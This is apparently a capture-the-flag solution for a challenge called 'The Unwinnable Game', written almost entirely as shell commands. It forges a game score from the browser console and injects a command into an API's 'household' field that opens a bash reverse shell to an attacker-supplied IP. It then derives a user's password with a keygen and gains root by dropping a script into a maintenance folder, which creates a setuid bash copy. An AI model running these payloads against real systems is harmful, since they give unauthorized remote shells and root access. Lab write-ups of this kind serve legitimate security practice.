The Unwinnable Game
```bash
# 1. Flag 1 — forge score
# In browser console:
submitScore(100)

# 2. Flag 2 — RCE
nc -lvnp 4444
curl -s -X POST http://TARGET:31337/api/recover \
  --data-urlencode 'household=x;bash -c "bash -i >& /dev/tcp/YOUR_IP/4444 0>&1"'
cat ~/user.txt

# 3. Flag 3 — derive operator password
cd /opt/cypher-stream && python3 keygen.py
su operator

# 4. Flag 4 — operator note
cat ~/operator.txt

# 5. Flag 5 — root via maintenance drop
cat > ~/maintenance/pwn.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rb; chmod 4755 /tmp/rb
cp /root/root.txt /tmp/root.txt; chmod 644 /tmp/root.txt
EOF
chmod +x ~/maintenance/pwn.sh
# wait a few seconds
/tmp/rb -p
cat /tmp/root.txt
```